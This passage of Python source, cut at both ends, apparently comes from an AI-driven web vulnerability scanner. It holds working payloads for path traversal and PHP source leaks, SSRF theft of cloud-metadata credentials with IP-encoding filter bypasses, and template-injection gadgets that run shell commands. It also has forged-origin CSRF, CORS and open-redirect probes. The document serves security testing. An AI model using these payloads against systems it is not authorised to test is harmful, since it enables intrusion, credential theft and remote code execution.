            result = ("[!!!] XSS CONFIRMED — breakout survived UNENCODED adjacent to a canary "
                      "(executes in page context).\n")
            if contexts:
                result += f"Reflection context: {', '.join(sorted(contexts))}\n"
            for p in confirmed:
                result += f"  Payload: {p}\n"
            result += f"\nURL: {self._set_url_param(url, param, 'PAYLOAD', encode=False)}"
            return True, self._truncate(result)
        # SSTI detection using unique math expressions (1337*7331 = 9801547 — the TRUE product;
        # a stale wrong constant here used to make this check impossible to ever fire).
        ssti_tests = [("{{1337*7331}}", "9801547"), ("${1337*7331}", "9801547")]
        for payload, expected in ssti_tests:
            encoded = urllib.parse.quote(payload, safe="")
            test_url = self._set_url_param(url, param, encoded, encode=False)
            out, err, code = self._curl(test_url, include_response_headers=False, follow=False, timeout=10)
            body = out or ""
            if expected in body and "1337*7331" not in body and payload not in body:
                return True, self._truncate(f"[!!!] SSTI DETECTED via XSS test! {payload}={expected}\nURL: {test_url}")
        tail = ""
        if contexts:
            tail = (f"\nNOTE: input IS reflected (context: {', '.join(sorted(contexts))}) but breakout "
                    f"payloads were neutralised — the value is likely encoded/filtered for this context.")
        return True, self._truncate(f"[*] XSS not confirmed after {len(payloads)} payloads. "
                                    f"Endpoint: {url} [param={param}]{tail}")

    def _tool_lfi_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        payload = args.get("payload", "../../../../etc/passwd")
        import urllib.parse
        # Deep LFI payload matrix: varied traversal depths, encodings, wrappers,
        # null-byte, and high-value non-/etc/passwd targets (/proc/self/* leak the
        # running process env/cmdline; php://filter base64 exfiltrates source).
        depths = ["../" * n for n in (2, 4, 6, 8)]
        payloads = [payload]
        for d in depths:
            payloads.append(d + "etc/passwd")
        payloads += [
            "....//....//....//....//etc/passwd",         # ..// filter bypass
            "..%2f..%2f..%2f..%2fetc%2fpasswd",           # URL encoded
            "..%252f..%252f..%252fetc%252fpasswd",         # double URL encoded
            "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "/etc/passwd%00",                              # null byte (old PHP)
            "/etc/passwd\x00.png",
            "php://filter/convert.base64-encode/resource=/etc/passwd",   # wrapper
            "php://filter/convert.base64-encode/resource=index.php",     # source leak
            "php://filter/read=convert.base64-encode/resource=config.php",
            "file:///etc/passwd",                          # file protocol
            "/proc/self/environ",                          # process env (RCE via log/env)
            "/proc/self/cmdline",
            "../../../../../../proc/self/environ",
            "/var/log/apache2/access.log",                 # log poisoning target
            "/var/log/nginx/access.log",
            "expect://id",                                 # expect wrapper (RCE)
        ]
        import base64 as _b64
        lfi_strong = ["root:x:0:0:"]                     # /etc/passwd 1st field (strong)
        lfi_medium = ["/bin/bash", "/bin/sh", "daemon:x:", "www-data:x:"]
        sql_error_indicators = ["sql syntax", "mysql", "syntax error", "ora-", "postgresql"]

        # Baseline (un-injected) page — every content signature below must be ABSENT here, so a
        # help/docs/CTF-hint page that already shows /etc/passwd-like text cannot raise a false
        # positive. The old version never fetched a baseline.
        baseline_value = self._param_baseline(url, param, args)
        _bl_out, _, _ = self._send_param_request(
            url, param, baseline_value, args, include_response_headers=False, follow=False, timeout=15)
        baseline = _bl_out or ""
        base_low = baseline.lower()
        passwd_in_base = any(ind in baseline for ind in lfi_strong)
        win_in_base = ("[extensions]" in base_low or "[boot loader]" in base_low)

        def _lfi_fetch(p: str) -> str:
            # Pre-percent-encoded / null-byte payloads (..%252f, %2f, %00) must reach the server at
            # their intended encoding level — do NOT re-quote them (that double-encodes `%`→`%25` and
            # defeats the bypass). Plain path payloads are encoded exactly once by _set_url_param.
            pre_encoded = ("%" in p) or ("\x00" in p)
            val = p.replace("\x00", "%00")
            out, err, _ = self._send_param_request(
                url, param, val, args, payload_encoded=pre_encoded,
                include_response_headers=False, follow=False, timeout=20)
            turl = (self._set_url_param(url, param, val, encode=not pre_encoded)
                    if str(args.get("method", "GET")).upper() == "GET" else url)
            return out or err or ""

        def _b64_source_leak(body: str, needles: tuple) -> str:
            """Scan for a base64 BLOB embedded ANYWHERE in the body (real apps wrap the php://filter
            output in HTML, so the whole body is rarely pure base64) and return the decoded text if it
            contains one of `needles`. Reflection-proof: the needle is in the DECODED bytes, never the
            literal payload."""
            for blob in re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', body):
                try:
                    dec = _b64.b64decode(blob + "=" * (-len(blob) % 4)).decode("utf-8", "ignore")
                except Exception:
                    continue
                if any(n in dec for n in needles):
                    return dec
            return ""

        for p in payloads:
            result = _lfi_fetch(p)
            # Skip SQL-error responses (that's SQLi, not LFI)
            if any(ind in result.lower() for ind in sql_error_indicators):
                continue
            # php://filter base64 — decode an embedded blob and confirm source / passwd disclosure
            if "php://filter" in p and "base64" in p:
                dec = _b64_source_leak(result, ("<?php", "<?=", "root:x:0:0:"))
                if dec and "root:x:0:0:" in dec and not passwd_in_base:
                    return True, self._truncate(f"[!!!] LFI CONFIRMED - /etc/passwd via php://filter base64!\n"
                                                f"Payload: {p}\n\nDecoded (head):\n{dec[:400]}")
                if dec and ("<?php" in dec or "<?=" in dec):
                    return True, self._truncate(f"[!!!] LFI CONFIRMED - source disclosure via php://filter base64!\n"
                                                f"Payload: {p}\n\nDecoded source (head):\n{dec[:500]}")
            # Strong: /etc/passwd contents present now AND absent from the baseline
            if any(ind in result for ind in lfi_strong) and not passwd_in_base:
                return True, self._truncate(f"[!!!] LFI CONFIRMED - /etc/passwd READABLE!\nPayload: {p}\n\n{result[:600]}")
            # /proc/self/environ leak → chainable to RCE via log/env poisoning
            if "environ" in p and any(k in result for k in ("PATH=", "HTTP_USER_AGENT=", "USER=")) \
                    and not any(k in baseline for k in ("PATH=", "HTTP_USER_AGENT=", "USER=")):
                return True, self._truncate(f"[!!!] LFI CONFIRMED - /proc/self/environ READABLE (env leak, "
                                            f"chainable to RCE)!\nPayload: {p}\n\n{result[:600]}")
            # expect:// wrapper executing commands → RCE
            if p.startswith("expect://") and re.search(r'uid=\d+.*gid=\d+', result):
                return True, self._truncate(f"[!!!] LFI→RCE CONFIRMED - expect:// wrapper executed a command!\n"
                                            f"Payload: {p}\n\n{result[:400]}")
            # Medium: >=2 secondary indicators, absent from baseline
            fresh = [ind for ind in lfi_medium if ind in result and ind not in baseline]
            if len(fresh) >= 2:
                return True, self._truncate(f"[!!] LFI LIKELY - indicators {fresh} (absent from baseline)\n"
                                            f"Payload: {p}\n\n{result[:500]}")
        # Also test Windows paths
        win_payloads = ["..\\..\\..\\..\\windows\\win.ini", "..\\..\\..\\..\\boot.ini"]
        for p in win_payloads:
            result = _lfi_fetch(p)
            low = result.lower()
            if ("[extensions]" in low or "[boot loader]" in low) and not win_in_base:
                return True, self._truncate(f"[!!!] LFI CONFIRMED - Windows file readable!\nPayload: {p}\n\n{result[:600]}")
        return True, (f"[*] LFI not confirmed on param '{param}' after {len(payloads)+len(win_payloads)} "
                      f"payloads (traversal/encodings/wrappers/null-byte, baseline-gated). Endpoint: {url}")

    def _tool_ssrf_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "url")
        import urllib.parse
        
        results = []
        
        # Strategy 1: OOB callback (most reliable)
        if hasattr(self, '_oob_server') and self._oob_server and self._oob_server.is_active:
            oob_data = self._oob_server.generate_payload("ssrf", url, param)
            canary_id = oob_data.get("canary_id", "")
            callback_url = oob_data.get("http_callback", "")
            if callback_url:
                encoded = urllib.parse.quote(callback_url, safe="")
                self._send_param_request(
                    url, param, callback_url, args, include_response_headers=False,
                    follow=False, timeout=15)
                test_url = self._set_url_param(url, param, encoded, encode=False)
                # Check for OOB interaction
                import time as _t
                _t.sleep(5)
                if self._oob_server.has_interaction(canary_id, wait_seconds=5):
                    return True, self._truncate(
                        f"[!!!] SSRF CONFIRMED via OOB callback!\n"
                        f"Target made external request to: {callback_url}\n"
                        f"URL: {test_url}\n"
                        f"Canary: {canary_id}"
                    )
                results.append(f"[*] OOB callback sent ({callback_url}) — no interaction yet")
        
        # Baseline (un-injected) page — every in-band oracle below requires its signature to be
        # ABSENT here, so a page that naturally contains a token can't raise a false positive.
        baseline_value = self._param_baseline(url, param, args)
        _nb_out, _, _ = self._send_param_request(
            url, param, baseline_value, args, include_response_headers=False, follow=False, timeout=15)
        normal_body = (_nb_out or "").lower()

        def _strip_payload(body: str, *forms: str) -> str:
            """Remove the injected URL (and its encodings) from the body so a plain REFLECTION of
            our own payload can never satisfy an oracle — only content the server actually fetched."""
            hay = (body or "").lower()
            for fm in forms:
                if fm:
                    for v in (fm, urllib.parse.quote(fm, safe=""), urllib.parse.quote(fm)):
                        hay = hay.replace(v.lower(), "")
            return hay

        # Strategy 2: Cloud metadata endpoints (IMDSv1, IMDSv2, GCP, Azure)
        # IMDSv1 (direct GET)
        metadata_tests = [
            ("http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id", "instance-type", "local-ipv4"], None),
            ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", ["accesskeyid", "secretaccesskey"], None),
            # GCP requires Metadata-Flavor header
            ("http://metadata.google.internal/computeMetadata/v1/?recursive=true", ["project-id", "numericprojectid", "serviceaccounts"], "Metadata-Flavor: Google"),
            # Azure IMDS
            ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", ["azenvironment", "vmid", "subscriptionid"], "Metadata: true"),
        ]
        for payload_url, indicators, extra_header in metadata_tests:
            encoded = urllib.parse.quote(payload_url, safe="")
            header_flag = f"-H '{extra_header}'" if extra_header else ""
            out, err, code = self._send_param_request(
                url, param, payload_url, args, include_response_headers=False,
                follow=False, timeout=15, extra=header_flag)
            test_url = self._set_url_param(url, param, encoded, encode=False)
            body = out or err or ""
            hay = _strip_payload(body, payload_url)
            # strong, metadata-specific tokens: require >=2 present now AND absent from the baseline
            matches = [ind for ind in indicators if ind in hay and ind not in normal_body]
            if len(matches) >= 2:
                return True, self._truncate(
                    f"[!!!] SSRF CONFIRMED - cloud metadata accessible (server-fetched, absent from baseline)!\n"
                    f"Payload: {payload_url}\nParam: {param}\nURL: {test_url}\n"
                    f"Matched metadata fields: {matches}\n\n{body[:600]}"
                )

        # IMDSv2 token-based workflow (AWS enforces PUT for token)
        # Step 1: Try to acquire token via SSRF
        imdsv2_token_url = "http://169.254.169.254/latest/api/token"
        encoded_token_url = urllib.parse.quote(imdsv2_token_url, safe="")
        token_test = self._set_url_param(url, param, encoded_token_url, encode=False)
        # IMDSv2 needs PUT method with TTL header - test if app forwards PUT
        out_t, _, _ = self._curl(
            token_test, method="PUT",
            headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
            include_response_headers=False, follow=False, timeout=15)
        token = (out_t or "").strip()
        # A real IMDSv2 token is an opaque base64-ish blob — NOT HTML. The old check ("len>20 and no
        # <!DOCTYPE") treated the app's normal HTML page as a "token" and raised a false finding, so
        # require a strict token charset, a sane length, and absence from the baseline. The token
        # alone is NEVER reported — only an actual CREDENTIAL exfil below confirms.
        token_ok = (token and 20 <= len(token) <= 200
                    and bool(re.fullmatch(r'[A-Za-z0-9+/=_\-]+', token))
                    and token.lower() not in normal_body)
        if token_ok:
            for meta_path in ["/latest/meta-data/iam/security-credentials/",
                              "/latest/user-data",
                              "/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance"]:
                meta_url = urllib.parse.quote(f"http://169.254.169.254{meta_path}", safe="")
                meta_test = self._set_url_param(url, param, meta_url, encode=False)
                out_m, _, _ = self._curl(
                    meta_test, headers={"X-aws-ec2-metadata-token": token},
                    include_response_headers=False, follow=False, timeout=15)
                body_m = out_m or ""
                # Confirm only on real AWS credential fields that are ABSENT from the baseline page.
                if any(k in body_m for k in ["AccessKeyId", "SecretAccessKey"]) \
                        and "accesskeyid" not in normal_body:
                    return True, self._truncate(
                        f"[!!!] SSRF + IMDSv2 CONFIRMED - AWS credentials exfiltrated!\n"
                        f"Path: {meta_path}\n\n{body_m[:600]}"
                    )
        
        # Strategy 3: Internal service probing (multi-protocol: http/dict/file/gopher).
        # Confirm ONLY on a genuine back-end PROTOCOL BANNER that is (a) specific (never a generic
        # HTML token like <title>), (b) still present after stripping our injected payload from the
        # body (so a reflection of the payload URL cannot match), and (c) ABSENT from the baseline.
        # The old "response differs from the normal page" diff is removed outright — CSRF
        # tokens / nonces / timestamps make every dynamic page "different" on every fetch, which was
        # the source of the phantom "internal service / 127.0.0.1:22" false positives.
        internal_payloads = [
            ("http://127.0.0.1:22", ["ssh-2.0", "openssh_"]),
            ("http://127.0.0.1:3306", ["mysql_native_password", "mariadb", "is not allowed to connect to this"]),
            ("dict://127.0.0.1:6379/info", ["redis_version:", "used_memory:", "# server"]),
            ("gopher://127.0.0.1:6379/_INFO", ["redis_version:", "used_memory:"]),
            ("file:///etc/passwd", ["root:x:0:0:"]),
            ("file:///c:/windows/win.ini", ["[extensions]", "[fonts]"]),
        ]
        for payload_url, indicators in internal_payloads:
            encoded = urllib.parse.quote(payload_url, safe="")
            test_url = self._set_url_param(url, param, encoded, encode=False)
            out, err, code = self._curl(test_url, include_response_headers=False, follow=False, timeout=15)
            body = out or err or ""
            hay = _strip_payload(body, payload_url)
            hit = next((ind for ind in indicators if ind in hay and ind not in normal_body), None)
            if hit:
                return True, self._truncate(
                    f"[!!!] SSRF CONFIRMED — server reached internal service {payload_url} and returned a "
                    f"back-end banner absent from the baseline ('{hit}').\nParam: {param}\nURL: {test_url}\n\n{body[:500]}")

        # Strategy 4: cloud-metadata via IP-representation bypasses. Many SSRF filters
        # blocklist the literal "169.254.169.254" but miss decimal/hex/octal/IPv6 forms.
        meta_path = "/latest/meta-data/"
        meta_ind = ["ami-id", "instance-id", "instance-type", "local-ipv4", "iam/security-credentials", "block-device-mapping"]
        bypass_hosts = [
            "169.254.169.254",              # literal (baseline)
            "2852039166",                   # decimal
            "0xA9FEA9FE",                   # hex
            "0251.0376.0251.0376",          # octal
            "[::ffff:169.254.169.254]",     # IPv4-mapped IPv6
            "169.254.169.254.",             # trailing dot
            "metadata.google.internal",     # GCP hostname
        ]
        for h in bypass_hosts:
            payload_url = f"http://{h}{meta_path}"
            encoded = urllib.parse.quote(payload_url, safe="")
            test_url = self._set_url_param(url, param, encoded, encode=False)
            extra_h = "-H 'Metadata-Flavor: Google'" if "google" in h else ""
            out, _, _ = self._curl(test_url, extra=extra_h, include_response_headers=False,
                                   follow=False, timeout=12)
            body = out or ""
            hay = _strip_payload(body, payload_url)
            matches = [ind for ind in meta_ind if ind in hay and ind not in normal_body]
            if len(matches) >= 2:
                bypass = "" if h == "169.254.169.254" else f" (via filter-bypass representation '{h}')"
                return True, self._truncate(
                    f"[!!!] SSRF CONFIRMED — cloud metadata reachable{bypass} (absent from baseline)!\n"
                    f"Payload: {payload_url}\nParam: {param}\nURL: {test_url}\nFields: {matches}\n\n{body[:600]}")

        if results:
            poc = self._set_url_param(url, param, "PAYLOAD_URL", encode=False)
            return True, self._truncate("\n".join(results) + f"\nTest URL shape: {poc}")

        # No strong indicator — report cleanly (NOT as a finding) so the AI moves on.
        return True, (f"[*] SSRF not confirmed on param '{param}' (no OOB callback, no metadata/"
                      f"internal-service banner absent-from-baseline). Endpoint: {url}")

    def _tool_ssti_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "name")
        import urllib.parse
        import random as _random
        # RANDOM 4-digit factors computed at RUNTIME so the product (a) can never appear naturally
        # on the page, (b) can never go stale, and (c) is absent from the literal payload
        # (reflection-proof). Two distinct pairs cross-verify. NOTE: the product MUST be the TRUE
        # a*b — an earlier version hard-coded WRONG constants (1337*7331 as 9801447, true value
        # 9801547), which made Phase-1 detection silently impossible. Computing at runtime removes
        # that entire class of bug.
        a1, b1 = _random.randint(1000, 9999), _random.randint(1000, 9999)
        a2, b2 = _random.randint(1000, 9999), _random.randint(1000, 9999)
        p1, p2 = str(a1 * b1), str(a2 * b2)
        ssti_tests = [
            (f"{{{{{a1}*{b1}}}}}", p1, f"{a1}*{b1}"),   # Jinja2/Twig/Nunjucks/Pebble
            (f"${{{a1}*{b1}}}", p1, f"{a1}*{b1}"),        # FreeMarker/Velocity/JSP-EL/Mako
            (f"#{{{a1}*{b1}}}", p1, f"{a1}*{b1}"),        # Ruby ERB-style / Thymeleaf
            (f"<%= {a1}*{b1} %>", p1, f"{a1}*{b1}"),      # ERB / JSP scriptlet
            (f"%{{{a1}*{b1}}}", p1, f"{a1}*{b1}"),        # OGNL / Struts2
            (f"{{{{{a2}*{b2}}}}}", p2, f"{a2}*{b2}"),     # cross-verify (different product)
        ]
        base_value = self._param_baseline(url, param, args)
        base_out, _, _ = self._send_param_request(
            url, param, base_value, args, include_response_headers=False, follow=False, timeout=15)
        baseline = base_out or ""
        confirmed = []
        for expression, expected, raw_math in ssti_tests:
            if expected in baseline:          # product already on the page → oracle unusable here
                continue
            out, err, code = self._send_param_request(
                url, param, expression, args, include_response_headers=False, follow=False, timeout=15)
            encoded = urllib.parse.quote(expression, safe="")
            test_url = self._set_url_param(url, param, encoded, encode=False)
            body = out or ""
            # The EVALUATED product must appear, while NEITHER the literal template NOR the raw
            # `a*b` arithmetic is what we matched — only a real template evaluation counts.
            if expected in body and expression not in body and raw_math not in body:
                confirmed.append(f"{expression} = {expected}")

        # ── SSTI → RCE confirmation: turn "template evaluates math" into proven
        # command execution using engine-specific gadgets that echo a unique canary.
        # (Execution is proven when the canary returns WITHOUT the literal command.) ──
        import uuid as _uuid
        can = "rce" + _uuid.uuid4().hex[:8]
        rce_payloads = [
            # Jinja2 / Flask
            f"{{{{cycler.__init__.__globals__.os.popen('echo {can}').read()}}}}",
            f"{{{{config.__class__.__init__.__globals__['os'].popen('echo {can}').read()}}}}",
            f"{{{{self.__init__.__globals__.__builtins__.__import__('os').popen('echo {can}').read()}}}}",
            # Twig (PHP)
            f"{{{{['echo {can}']|map('system')|join(',')}}}}",
            f"{{{{['echo {can}']|filter('system')}}}}",
            # Smarty (PHP)
            f"{{system('echo {can}')}}",
            # Freemarker (Java)
            f'${{"freemarker.template.utility.Execute"?new()("echo {can}")}}',
            # Ruby ERB
            f"<%= `echo {can}` %>",
            f"<%= IO.popen('echo {can}').read %>",
            # Mako
            f"${{__import__('os').popen('echo {can}').read()}}",
        ]
        for pl in rce_payloads:
            out, _, _ = self._send_param_request(
                url, param, pl, args, include_response_headers=False, follow=False, timeout=15)
            enc = urllib.parse.quote(pl, safe="")
            test_url = self._set_url_param(url, param, enc, encode=False)
            body = out or ""
            if can in body and f"echo {can}" not in body:
                return True, self._truncate(
                    f"[!!!] SSTI → REMOTE CODE EXECUTION CONFIRMED in param '{param}'!\n"
                    f"Gadget executed `echo {can}` and returned '{can}' (without the command text).\n"
                    f"Payload: {pl}\nURL: {test_url}\n"
                    f"Impact: full server-side code execution — escalate to a shell.")

        if len(confirmed) >= 2:
            return True, self._truncate(f"[!!!] SSTI CONFIRMED with {len(confirmed)} expressions (template "
                                        f"evaluates injected math; try engine-specific RCE gadgets)!\n"
                                        + "\n".join(f"  {c}" for c in confirmed)
                                        + f"\nURL: {self._set_url_param(url, param, 'PAYLOAD', encode=False)}")
        elif len(confirmed) == 1:
            return True, self._truncate(f"[!!] SSTI LIKELY - {confirmed[0]}\n"
                                        f"URL: {self._set_url_param(url, param, 'PAYLOAD', encode=False)}\n"
                                        f"Needs manual verification.")

        # Fallback: a plain {{7*7}} family — confirm ONLY if 49 is RETURNED (evaluated), never on
        # mere reflection of the literal (the old fallback flagged reflection, a false positive).
        if "49" not in baseline:
            for fb in ("{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "%{7*7}"):
                out, _, _ = self._send_param_request(
                    url, param, fb, args, include_response_headers=False, follow=False, timeout=15)
                enc = urllib.parse.quote(fb, safe="")
                turl = self._set_url_param(url, param, enc, encode=False)
                b = out or ""
                if "49" in b and fb not in b and "7*7" not in b:
                    return True, self._truncate(
                        f"[!!] SSTI LIKELY in '{param}': {fb} evaluated to 49 (reflection-proof).\n"
                        f"URL: {turl}\nConfirm the engine with RCE gadgets.")
        return True, (f"[*] SSTI not confirmed on param '{param}' — no template engine evaluated the "
                      f"injected math (tried Jinja2/Twig/Freemarker/Velocity/ERB/OGNL + RCE gadgets).")

    def _tool_csrf_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        # Auth-aware fetch: CSRF only matters for a request an authenticated victim
        # could be tricked into making, so ride the session if one is set — that way
        # we see the REAL (post-login) forms, not the anonymous landing page.
        out, err, code = self._curl(url, include_response_headers=True, timeout=20)
        resp = out or err
        resp_lower = resp.lower()
        # Split headers/body to analyse cookies vs. markup separately.
        parts = resp.split("\r\n\r\n", 1)
        header_blob = (parts[0] if parts else resp).lower()
        body = parts[1] if len(parts) > 1 else resp

        findings, notes = [], []
        from urllib.parse import urljoin as _urljoin

        # ── SameSite cookie posture FIRST — it decides whether browser CSRF is even possible. A
        # session cookie with SameSite=Lax/Strict is NOT sent on a cross-site POST, so the app is not
        # CSRF-exploitable regardless of tokens (this is the modern default and the key FP guard). ──
        set_cookies = re.findall(r'set-cookie:\s*([^\r\n]+)', header_blob, re.I)
        session_cookies = [c for c in set_cookies
                           if re.search(r'sess|sid|auth|token|login', c.split("=", 1)[0], re.I)]
        state_cookies = session_cookies or set_cookies
        samesite_hardened = bool(state_cookies) and all(
            ('samesite=strict' in c or 'samesite=lax' in c) for c in state_cookies)
        weak_samesite = [c for c in set_cookies if 'samesite=strict' not in c and 'samesite=lax' not in c]

        # ── Per-form analysis (no blanket "any form w/o token = CRITICAL"). Token detection matches
        # hidden-input FIELD NAMES only, so a CSP script-nonce in the body can't mask a missing token. ──
        forms = re.findall(r'<form\b[^>]*>.*?</form>', body, re.I | re.S)
        state_changing_unprotected = []
        for fm in forms:
            m_method = re.search(r'method=["\']?\s*(post|get)', fm, re.I)
            method = (m_method.group(1).upper() if m_method else "GET")
            field_names = [n.lower() for n in re.findall(r'name=["\']([^"\']+)["\']', fm, re.I)]
            has_token = any(any(t in fn for t in self._CSRF_TOKEN_MARKERS) for fn in field_names)
            is_login = bool(re.search(r'type=["\']?password', fm, re.I))
            m_action = re.search(r'action=["\']([^"\']*)["\']', fm, re.I)
            raw_action = (m_action.group(1) if m_action else "") or ""
            action = _urljoin(url, raw_action) if raw_action else url
            # GET forms cannot perform CSRF-sensitive state changes → not a finding.
            if method != "POST":
                continue
            if has_token:
                continue
            if is_login:
                notes.append(f"[low] Login/auth form without CSRF token: {action}")
                continue
            state_changing_unprotected.append(action)

        if state_changing_unprotected:
            if samesite_hardened:
                # Browser won't send the session cookie cross-site → not exploitable; record as low.
                notes.append(
                    f"[low] {len(state_changing_unprotected)} state-changing POST form(s) lack a CSRF token, "
                    f"but the session cookie is SameSite={'Strict/Lax'} — browser CSRF is blocked. Defence-in-"
                    f"depth only (add tokens); not exploitable as-is.")
            else:
                sev = "medium" if self._auth_cookies else "low"
                findings.append(
                    f"[{sev}] {len(state_changing_unprotected)} state-changing POST form(s) without a CSRF "
                    f"token AND no SameSite-hardened session cookie:")
                for a in state_changing_unprotected[:5]:
                    findings.append(f"    - {a}")
                if not self._auth_cookies:
                    findings.append("    (severity capped: scanning UNAUTHENTICATED — set_auth/login for a "
                                    "definitive authenticated CSRF verdict)")

        # ── Active differential: only meaningful with a session AND a non-SameSite-hardened cookie. ──
        if state_changing_unprotected and self._auth_cookies and not samesite_hardened:
            act_url = state_changing_unprotected[0]   # already absolutised via urljoin above
            o2, e2, _ = self._curl(
                act_url or url, method="POST", data="csrf_probe=1",
                headers={"Origin": "https://evil.example", "Referer": "https://evil.example/"},
                include_response_headers=True, follow=False, timeout=15)
            r2 = (o2 or e2).lower()
            status = re.search(r'http/\d(?:\.\d)?\s+(\d{3})', r2)
            code2 = status.group(1) if status else "?"
            rejected = code2 in ("401", "403", "419") or 'csrf' in r2 or 'forbidden' in r2
            if not rejected and code2.startswith(("2", "3")):
                findings.append(
                    f"[medium] CSRF plausible (tentative) — authenticated cross-origin POST was accepted "
                    f"(HTTP {code2}) with a forged Origin, no token, and a session cookie that lacks "
                    f"SameSite=Lax/Strict, at {act_url or url}. NOTE: curl always sends the cookie, so "
                    f"confirm in a real browser (the cookie's SameSite is what ultimately decides).")
            else:
                notes.append(f"[*] Cross-origin authed POST was rejected/challenged (HTTP {code2}) — protected.")

        if findings:
            out_lines = findings + (["", "Notes:"] + notes if notes else [])
            return True, self._truncate("\n".join(out_lines) + f"\n\nURL: {url}")
        if weak_samesite:
            notes.append(f"[low] {len(weak_samesite)} cookie(s) without SameSite=Lax/Strict — CSRF risk increased")
        if notes:
            return True, self._truncate("\n".join(notes) + f"\n\nURL: {url}")
        return True, f"[*] CSRF protections appear to be in place for {url}"

    def _tool_cors_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        import urllib.parse as _up
        host = _up.urlparse(url if "//" in url else "http://" + url).netloc or url
        # Origin classes probing distinct trust-check bugs (not just "arbitrary"):
        #  - full arbitrary reflection
        #  - null origin (sandboxed iframe / redirect / data: doc)
        #  - "<host>.evil.com"  → startswith(host) / prefix-match bug
        #  - "evil<host>" / "<host>evil.com" → naive endswith / substring bug (missing dot)
        #  - "http://<host>"    → scheme-downgrade trust
        origins = [
            "https://evil.com",
            "null",
            f"https://{host}.evil.com",
            f"https://{host}evil.com",
            f"https://evil-{host}",
            f"http://{host}",
        ]
        origins = list(dict.fromkeys(origins))
        results = []
        for origin in origins:
            out, err, code = self._curl(
                url, headers={"Origin": origin}, include_response_headers=True,
                follow=False, timeout=15)
            resp = out or err
            # Parse the ACAO header VALUE precisely — the old check matched a bare
            # "*" anywhere in the body/headers and mis-fired constantly.
            m = re.search(r'access-control-allow-origin:\s*([^\r\n]+)', resp, re.I)
            if not m:
                continue
            acao = m.group(1).strip()
            creds = bool(re.search(r'access-control-allow-credentials:\s*true', resp, re.I))
            reflected = acao == origin or (origin == "null" and acao.lower() == "null")
            wildcard = acao == "*"
            if reflected and creds:
                results.append(
                    f"[!!!] CORS misconfiguration — origin reflected with credentials: "
                    f"'{origin}' echoed in ACAO with ACAC:true → full cross-origin read of "
                    f"authenticated responses.")
            elif reflected:
                results.append(
                    f"[info] Arbitrary origin '{origin}' reflected in ACAO but WITHOUT "
                    f"Access-Control-Allow-Credentials — an attacker page cannot read authenticated "
                    f"responses, so this is only relevant if this endpoint returns sensitive data to "
                    f"UNAUTHENTICATED callers. Not a credentialed-CORS vulnerability.")
            elif wildcard and creds:
                results.append(
                    f"[!!!] CORS misconfiguration — ACAO:* combined with credentials (browsers "
                    f"reject, but the server config is broken).")
            elif wildcard:
                results.append(
                    f"[low] Wildcard CORS — ACAO:* at {url}; only sensitive if the endpoint "
                    f"returns private data.")
        if results:
            return True, self._truncate("\n".join(dict.fromkeys(results)))
        return True, "[*] CORS properly configured — no origin reflection detected."

    def _tool_open_redirect_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "url")
        import urllib.parse
        # Multiple redirect payloads for bug bounty
        payloads = [
            "https://evil.com",
            "//evil.com",
            "/\\evil.com",
            "https://evil.com%00",
            "https://evil.com%23",
            "////evil.com",
            "https:///evil.com",
            "//%2F/evil.com",
        ]
        for payload in payloads:
            encoded = urllib.parse.quote(payload, safe='')
            out, err, code = self._send_param_request(
                url, param, payload, args, include_response_headers=True, follow=False,
                extra="--max-redirs 0", timeout=15)
            test_url = self._set_url_param(url, param, encoded, encode=False)
            resp = out or err or ""
            loc = re.search(r"(?im)^location:\s*(.+)$", resp)
            if not loc:
                continue
            loc_val = loc.group(1).strip()
            # Confirm by the Location's actual destination HOST, not a substring: resolve the value
            # (normalising '\' which browsers treat as '/') against the request origin, then require
            # the resolved host to BE the attacker host. This rejects same-origin redirects that
            # merely carry 'evil.com' inside a query parameter (the old substring false positive).
            dest = urllib.parse.urljoin(url, loc_val.replace("\\", "/"))
            host = (urllib.parse.urlsplit(dest).hostname or "").lower()
            if host == "evil.com" or host.endswith(".evil.com"):
                return True, self._truncate(
                    f"[!!!] OPEN REDIRECT CONFIRMED — Location redirects OFF-SITE to attacker host.\n"
                    f"Payload: {payload}\nLocation: {loc_val}\nResolved host: {host}\nURL: {test_url}")
        return True, f"[*] No open redirect found on {url} param={param} (no off-site Location host)."

    def _tool_idor_test(self, args: dict) -> tuple[bool, str]:
        """Test for Insecure Direct Object Reference.

        IDOR is *authorization* failure: accessing another principal's object. The
        old heuristic (">2 distinct response strings ⇒ potential IDOR") fired on
        any mix of 200/404/403 sizes and produced constant false positives. This
        version only flags when MULTIPLE distinct object IDs each return a
        substantive HTTP 200 body of DIFFERING size (i.e. real, different records
        are being served for guessed IDs) and makes clear that authenticated
        access is what makes the signal meaningful.
        """
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "id")
        second_cookie = str(args.get("other_cookie", "") or args.get("victim_cookie", ""))

        results = []
        served = {}   # id -> (code, size)
        for test_id in ["1", "2", "3", "100", "999", "0", "-1"]:
            test_url = self._set_url_param(url, param, test_id, encode=True)
            # _curl injects the session automatically → tests authenticated access.
            out, err, code = self._send_param_request(
                url, param, test_id, args, include_response_headers=False, follow=False,
                extra="-o /dev/null -w '%{http_code}:%{size_download}'", timeout=15)
            resp = (out or err or "").strip()
            results.append(f"  {param}={test_id}: {resp}")
            m = re.match(r'(\d{3}):(\d+)', resp)
            if m:
